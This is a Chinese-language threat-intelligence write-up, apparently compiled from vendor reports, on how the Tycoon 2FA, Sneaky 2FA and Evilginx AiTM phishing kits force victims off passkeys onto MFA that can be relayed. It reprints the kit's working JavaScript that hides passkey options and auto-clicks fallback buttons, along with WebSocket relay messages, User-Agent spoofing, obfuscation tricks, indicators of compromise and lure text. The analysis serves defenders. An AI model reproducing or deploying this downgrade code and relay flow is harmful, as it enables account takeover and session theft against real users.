# [事件] Tycoon2FA与Evilginx篡改UA与DOM轮询强制降级Passkey认证

* **攻击类型**：密码框诱导 · 基于 AiTM 反向代理 User-Agent 篡改与前端 DOM 定时轮询的 FIDO2 / Passkey 抗钓鱼认证强制降级攻击
* **活跃时间与地区**：2023 年 8 月 `Tycoon 2FA` 出现、2024 年 2 月新版加强反检测与 WebSocket 通信、2024 年 10 月起 `Sneaky 2FA` 活跃、2025 年 8 月 Proofpoint 公开 `Evilginx` FIDO 降级 phishlet 验证、2025–2026 年持续演进（2026 年 3 月 `Tycoon 2FA` 遭多方查封后于 5 月仍新增设备代码钓鱼，7 月起在 Push 情报名录标记为不活跃，但同类技术迅速扩散至 `BigBear 2.0`、`Sneaky 2FA`、`FlowerStorm`、`VoidProxy` 等套件） · 全球企业 Microsoft 365（Entra ID）与 Google Workspace 账户 · 微软 2026 数字防御报告显示 AiTM 占所有已识别钓鱼技术的 44.6%，eSentire 2026 报告显示 PhaaS 套件涉及 63% 账号接管事件，Push Security 追踪超过 80 种攻击套件（其中 95% 使用机器人防护门禁、89% 域名存活不足 2 天、50% 载荷经邮件外渠道触达）；截至 2025 年中 `Tycoon 2FA` 约占微软拦截钓鱼的 62%，Sekoia 2023 年 8 月至 2024 年 3 月监测到超 1,200 个 `Tycoon 2FA` 域名，关联比特币钱包 `19NReVFKJsYYCCFLq1uNKYrUqQE2bB4Jwx` 录得约 700 笔入账、总额超 \$250,000 美元；`Sneaky 2FA` 截至 2025 年 1 月初被发现约 100 个域名，月费 \$200 美元；Push 追踪的 150 起公开泄露事件中约四分之三以窃取 SaaS（Salesforce、Snowflake、Jira、GitHub、Zendesk 等）数据告终
* **涉事软件与样本**：
  * 钓鱼套件与降级模块：`Tycoon 2FA`（运营/开发者：`Saad Fridi` / `Storm-1747` / `Saad Tycoon Group`，Telegram 频道 `hxxps://t.me/tycoon_2fa_Link`，曾复用 `Dadsec OTT` 面板与部分代码）、`Evilginx`（FIDO Downgrade phishlet）、`BigBear 2.0`（基于 Evilginx 自动降级 FIDO2/Passkey 的商业 PhaaS）、`Sneaky 2FA`（Telegram `@SneakyLog_bot` 与 `@SneakySupport_bot` 运营的 `"Sneaky Log"` 服务，复用 `W3LL OV6` 认证中继代码，2025 年 11 月新增 BitB 弹窗）、`Mamba 2FA`、`Whisper 2FA`、`FlowerStorm`、`VoidProxy`、`DOMDIFFER`、`Doko's Panel`、`Work Panel`
  * 代表基础设施与特征哈希：
    * `Tycoon 2FA`：站点 `tycoongroup[.]ws`、`codecrafterspro[.]com`、`codecrafters[.]su`、`devcraftingsolutions[.]com`、`i9152.cisele0[.]com`、`7374.ginvet9[.]com`；资源特征 `myscr[0-9]{6}.js`、`pages-godaddy.css`、`pages-okta.css`、`/web6/assets/js/pages-head-top-web.min.js`；中央 C2 响应 `"0"` SHA-256 `5feceb66ffc86f38d952786c6d696c79c2dbc239dd4e91b46729d73a27fb57e9`；比特币收款地址 `19NReVFKJsYYCCFLq1uNKYrUqQE2bB4Jwx`
    * `Sneaky 2FA`：授权验证端 `sneakylog[.]store/api/key`、`185.125.100[.]81/api/key`、`101.99.92[.]124`；钓鱼域 `highnationservices[.]com`、`mysilverfox.com[.]my`、`kagumigroup[.]id` 等；内嵌 Base64 微软图标 SHA-256 `5d91563b6acd54468ae282083cf9ee3d2c9b2daa45a8de9cb661c2195b9f6cbf`，Base64 微软透明渐变背景 SHA-256 `8c4e78b1bc0a0923fccc0cd2d7ca06023b6ab15af079e6b19d7d5d2fddc5488d`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（多渠道诱饵投递与前置反爬挑战门禁）

* **行为序列与强迫交互**：
  1. 攻击者通过企业钓鱼邮件（如内嵌二维码的 PDF 附件 `Final Lien Waiver.pdf`、HTML/SVG 附件、HR/财务/电子签主题）、搜索广告、LinkedIn/Teams 消息或电话语音钓鱼向目标投递短生命周期链接（89% 的域名存活不足 2 天），并在 URL 路径或 `#` 片段中以明文或 Base64 附带受害者企业邮箱，供后端 `autograb` 自动预填。
  2. 访问落地 URL 后，套件先运行多层反分析与机器人屏蔽门禁，避免安全扫描器看到真实登录页：
     * `Tycoon 2FA`（2024 年 2 月起的新版架构）首先加载无限加载 CSS 并向中央 C2 请求 `"0"` 或 `"1"`；返回 `"0"` 时才解码注入嵌有 Cloudflare Turnstile（后期演变为高频轮换的自研 HTML5 Canvas CAPTCHA）的 HTML 页面，并在页面底部展示特征提示语；前端将访客 IP（`bltdip`）、引用页（`bltdref`）、User-Agent（`bltdua`）及 `pagelink` 上报给客户域名，收到 `"success"` 后才重载跳转至邮箱提取页与登录页；同时检测 230 个安全厂商标识及 Selenium、Puppeteer、Playwright、PhantomJS、Burp Suite、Tor/数据中心 IP 与 Linux 浏览器 UA，异常访客一律跳转至无害页或 404。
     * `Sneaky 2FA` 首次 GET 请求先返回标题为 `"Gourmet Delights and Beverage"` 的美食内容无害网页，随后静默执行 `window.location.reload()` 加载伪装为微软主题的 Cloudflare Turnstile 页面（随机选取验证类 HTML 标题，内嵌反调试 JS），命中云厂商、VPN、代理或数据中心 IP 时通过 `href[.]li` 重定向至微软相关维基百科词条。
* **真实诱骗原话 / 界面文案**：

> **【前置安全检查与人机验证界面文案】**
> * `Tycoon 2FA` Cloudflare Turnstile 挑战页下方固定文案：`"this page is running browser checks to ensure your security"`（本页面正在运行浏览器检查以确保您的安全）
> * `Tycoon 2FA` 早期沿用 Dadsec OTT 的挑战页文案：`"While we are checking your browser..."`（正在检查您的浏览器……）
> * `Sneaky 2FA` 挑战页随机 HTML 标题：`Verify your account` / `Verify your identity` / `Verify your credentials` / `Verify your informations` / `Verify your email` / `Verify your login` / `Confirm your account` / `Confirm your identity` / `Confirm your credentials` / `Confirm your information` / `Confirm your email` / `Confirm your login` / `Signin to your account`（验证/确认您的账号、身份、凭据、信息、邮箱或登录）
> * `Sneaky 2FA` 首跳无害掩护页标题：`"Gourmet Delights and Beverage"`

#### 阶段 2：规避 Passkey 域名绑定并构造降级条件

* **行为序列与强迫交互**：
  1. 受害者通过 CAPTCHA 并经静默邮件提取（如 `/?r<email>` 或 `/?rr<email>`）及重定向页（HTML 仅含 `"Redirecting to"`）进入高仿微软或 Google 认证页面，用户名框已由系统自动预填。
  2. FIDO2 硬件安全密钥、Windows Hello for Business 与 Passkey（通行密钥）在密码学上将认证响应严格绑定至真实服务域名（TLS Origin），因此标准 AiTM 反向代理一旦遭遇 FIDO 挑战便会直接报错失败。
  3. 为突破这一限制，攻击者利用大多数机构仍为账号保留「短信验证码、Authenticator App、TOTP 或备用密码」作为恢复或兼容备选项的现状，在代理服务层与客户端页面 DOM 层双向封堵 Passkey 入口，迫使受害者退回可被中间人中继的传统 MFA 通道。（此外，部分工具同步配合设备代码/OAuth 授权钓鱼直接绕过代理域名校验，或如 `Sneaky 2FA` 自 2025 年 11 月起叠加 Browser-in-the-Browser 假地址栏弹窗增强视觉欺骗。）
* **真实诱骗原话 / 界面文案**：原文未披露本阶段独立诱骗原话。

#### 阶段 3：端内强迫交互——UA 篡改报错降级与 DOM 500ms 轮询静默抹除/跳过

* **行为序列与强迫交互**：
  1. **路径 A（代理层篡改 User-Agent 触发 Microsoft Entra ID 原生报错降级）**：在 Proofpoint 验证的 `Evilginx` FIDO 降级 phishlet 及商业套件 `BigBear 2.0` 中，反向代理向微软 Entra ID 转发认证流量时，刻意将 HTTP 请求头中的 `User-Agent` 篡改为微软官方文档中明确不支持 FIDO2 通行密钥的环境组合（例如在 Windows 平台上伪报为 Safari 浏览器）。微软认证服务端据此判定受害者当前浏览器不兼容 FIDO2，主动向前端返回原生登录错误提示页面，迫使受害者点击选择备用登录方式，进而进入 Microsoft Authenticator 验证码、SMS OTP 或其他弱 MFA 交互界面。
  2. **路径 B（端侧 DOM 500ms 定时轮询静默抹除与自动代点回退）**：根据 Push Security 披露的 `Tycoon 2FA` 前端源码，高仿 Google / 云登录页会在受害者无感知的情况下启动三个 500 毫秒间隔的 `setInterval` 定时器，强行剥夺 Passkey 选项并自动触发降级：
     * **`removePasskey()`（隐藏并禁用通行密钥选项）**：每 500ms 扫描 `.aZvCDf` 类元素，一旦文本精确匹配 `"Use your passkey"`，立即将其样式设为 `pointerEvents = "none"` 且 `display = "none"`，使用户在可选列表里根本看不见也点不到 Passkey；
     * **`skipPasskey()`（自动代点「尝试其他方式」跳过）**：每 500ms 检测页面主标题 `#headingText`，一旦出现 `"Use your passkey to confirm it's really you"`，立即查找文本以 `"Try another way"` 开头的按钮并调用 `.click()` 自动点击，强行将流程跳转至备用 MFA 选择页；
     * **`skipEnablePasskey()`（自动代点「暂不」阻止创建通行密钥）**：每 500ms 检索 `.dMNVAe` 元素是否以 `"Only create a passkey if this is your device."` 开头，若命中则自动点击文本为 `"Not now"` 的按钮，阻止受害者在过程中启用或注册新的 Passkey。
  3. **实时双向中继交互**：受害者在被迫降级后输入密码并选择传统 MFA（如 Authenticator 应用数字匹配、应用 OTP、短信 OTP 或电话验证）时，`Tycoon 2FA` 前端通过 `socket.io` WebSocket 通道（如 `/web6socket/socket.io/?type=User&appnum=1&EIO=4&transport=websocket`）发送 `enteremail`、`enterpassword`、`waitauth` 指令，服务端则通过商业代理将请求转发至微软官方 API，并把微软下发的数字匹配码（如 `"authappcode": "39"`）及错误提示实时回传渲染给受害者；`Sneaky 2FA` 则在客户端通过 `/index` -> `/verify` -> `/validate` 表单交互，由 PHP 服务端直连微软 `/login`、`/SAS/BeginAuth`、`/SAS/ProcessAuth`、`/SAS/EndAuth`、`/kmsi` 接口完成中继。
* **真实诱骗原话 / 界面文案**：

> **【DOM 自动劫持匹配与交互界面文案】**
> * `Tycoon 2FA` 前端 JS 静默隐藏的选项文本：`"Use your passkey"`（使用您的通行密钥）
> * `Tycoon 2FA` 前端 JS 命中后自动代点回退的界面标题与按钮：`"Use your passkey to confirm it's really you"`（使用您的通行密钥确认确实是您本人） → 自动点击 `"Try another way"`（尝试其他方式）
> * `Tycoon 2FA` 前端 JS 命中后自动跳过的注册提示与按钮：`"Only create a passkey if this is your device."`（仅在这是您的设备时才创建通行密钥。） → 自动点击 `"Not now"`（暂不）
> * `Tycoon 2FA` WebSocket 实时渲染至伪造 Microsoft Authenticator 验证页的文案：`"Open your Authenticator app, and enter the number shown to sign in."`（打开您的 Authenticator 应用，并输入显示的数字以登录。）、`"I can't use my Microsoft Authenticator app right now"`（我现在无法使用 Microsoft Authenticator 应用）、`"Forgot my password"`（忘记了我的密码）
> * `Sneaky 2FA` 拆分标签混淆后的伪造微软登录页文案：`"No account?"`（没有账号？） / `"Sign in"`（登录）

#### 阶段 4：窃取降级后会话 Cookie 并快速横向渗出数据

* **行为序列与强迫交互**：
  1. 受害者在降级后的传统 MFA 界面输入一次性验证码或批准推送通知后，真实身份提供商签发的完整会话 Cookie 被反向代理（如 Evilginx 控制台或 Tycoon 2FA / Sneaky 2FA 后端）实时捕获，受害者则被重定向至看似正常但无实际内容的合法页面以消除怀疑（`Tycoon 2FA` 默认跳转 `hxxps://login.microsoftonline[.]com/common/SAS/ProcessAuth` 错误页或不存在的 `hxxps://wetransfer[.]com/invoicedocument`，`Sneaky 2FA` 默认跳转 `hxxps://outlook.office365[.]com/Encryption/ErrorPage.aspx?src=0&code=10&be=DM8PR09MB6088&fe=1`）。
  2. 攻击者将窃得的会话 Cookie 导入自有浏览器即可接管账号（且因仅窃取浏览器会话，微软仅覆盖原生应用的 Token Protection 无法阻断；若代理剥离 Chrome DBSC 注册流程，会话同样保持未绑定状态可跨设备重放）。
  3. 接管完成后，攻击者往往在数分钟内注册自己的 MFA 方法或 Passkey 实现持久化，进而创建收件箱隐藏规则，并经由 SSO 横向访问 Salesforce、Snowflake、Jira、GitHub、Zendesk 等相连 SaaS 应用大批量导出敏感数据用于数据勒索。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`Tycoon 2FA` Passkey DOM 降级劫持完整 JavaScript 代码（Push Security 披露）**：
```javascript
// Analyst comment: Suppresses the 'Use your passkey' option by making it invisible and not clickable.
function removePasskey() {
    var challengeList = document.querySelectorAll(".aZvCDf");
    if (challengeList) {
        challengeList.forEach((challenge) => {
            if (challenge.innerText == "Use your passkey") {
                challenge.style.pointerEvents = "none";
                challenge.style.display = "none";
            }
        });
    }
}
var intervalID3 = setInterval(removePasskey, 500);

// Analyst comment: Clicks the 'Not now' button to prevent user from creating a passkey.
function skipEnablePasskey() {
    var buttons = document.querySelectorAll(".VfPpkd-vQzf8d");
    var isEnablePasskeyPage = Array.from(
        document.querySelectorAll(".dMNVAe")
    ).find((element) => {
        return element.textContent.startsWith(
            "Only create a passkey if this is your device."
        );
    });
    if (isEnablePasskeyPage) {
        buttons.forEach((element) => {
            if (element.textContent == "Not now") {
                element.click();
                clearInterval(intervalID4);
            }
        });
    }
}
var intervalID4 = setInterval(skipEnablePasskey, 500);

// Analyst comment: Clicks 'Try another way' button to prevent use of passkey.
function skipPasskey() {
    var header = document.querySelector("#headingText");
    if (header.textContent == "Use your passkey to confirm it's really you") {
        var skip_button = Array.from(document.querySelectorAll("button")).find(
            (element) => {
                return element.textContent.startsWith("Try another way");
            }
        );
        if (skip_button) {
            skip_button.click();
            clearInterval(intervalID5);
        }
    }
}
var intervalID5 = setInterval(skipPasskey, 500);
```
* **`Tycoon 2FA` WebSocket 中继报文与解混淆机制（Sekoia 逆向分析）**：
  * 前端在 Stage 4 解码 Base64 + XOR 混淆负载并加载 `socket.io`（4.6.0）与 `jquery-3.6.0.min.js`，再下载以 `javascript-obfuscator`（含 `_0x40e211` 等十六进制变量名）混淆的 Stage 5 2FA 中继脚本；最终通过 `urlo` 端点获取落地重定向 URL 并向 C2 POST `pagelink` 及 `httpbin[.]org` 查询到的公网 IP。
  * 典型 WebSocket 交互流：`["send_to_browser",{"route":"enteremail","arguments":["","chrome",""],"getresponse":1}]` → `["response_from_browser",{"message":"correct email",...}]` → `["send_to_browser",{"route":"enterpassword","arguments":[""],"getresponse":1}]` → `["response_from_browser",{"message":"approve auth request auth app","authappcode":"39","description":{"type":"text","text":"Open your Authenticator app, and enter the number shown to sign in."}}]` → `["send_to_browser",{"route":"waitauth","arguments":["app"],"getresponse":1}]`。
* **`Sneaky 2FA` HTML 标签插入混淆与「不可能的设备切换（Impossible Device Shift）」UA 特征（Sekoia 披露）**：
  * 页面通过插入空 `<a>` 与 `<b>` 标签打断明文关键词以躲避静态规则扫描：
```html
N<a class="kzoNmrYqOS"></a>o a<a class="kzoNmrYqOS"></a>cc<a class="kzoNmrYqOS"></a>ou<a class="kzoNmrYqOS"></a>nt?
S<b></b>i<b></b>g<b></b>n in
```
  * 在服务端对微软 365 API 的同一次 `correlation ID` 认证链路中，每个请求硬编码切换完全不同的 User-Agent（10 分钟内从 iOS Safari 跳变至 Windows Chrome、macOS Firefox 与 Windows Edge）：
    * `POST /login` (`Login:login`)：`Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0.3 Mobile/15E148 Safari/604.1`
    * `POST /SAS/BeginAuth` (`SAS:BeginAuth`)：`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36`
    * `POST /SAS/ProcessAuth` (`SAS:ProcessAuth`)：`Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/115.0`
    * `POST /SAS/EndAuth` (`SAS:EndAuth`)：`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 Edg/128.0.0.0 OS/10.0.22635`
    * `POST /kmsi` (`Kmsi:kmsi`)：`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Proofpoint Threat Insight: Don't Phish-let Me Down — FIDO Authentication Downgrade (2025)](https://www.proofpoint.com/us/blog/threat-insight/dont-phish-let-me-down-fido-authentication-downgrade)
  * [Sekoia: Tycoon 2FA — An in-depth analysis of the latest version of the AiTM phishing kit (2025)](https://www.sekoia.com/blog/tycoon-2fa-an-in-depth-analysis-of-the-latest-version-of-the-aitm-phishing-kit)
  * [Sekoia: Sneaky 2FA AiTM Phishing-as-a-Service Analysis (2025)](https://www.sekoia.com/blog/sneaky-2fa-exposing-a-new-aitm-phishing-as-a-service)
  * [Microsoft Security Blog: Inside Tycoon2FA — How a leading AiTM phishing kit operated at scale (2026-03-04)](https://www.microsoft.com/en-us/security/blog/2026/03/04/inside-tycoon2fa-how-a-leading-aitm-phishing-kit-operated-at-scale)
  * [Push Security: AiTM Phishing & How Attackers Are Getting Around Phishing-Resistant Passkeys (2026)](https://pushsecurity.com/blog/phishing-2-0-how-phishing-toolkits-are-evolving-with-aitm)
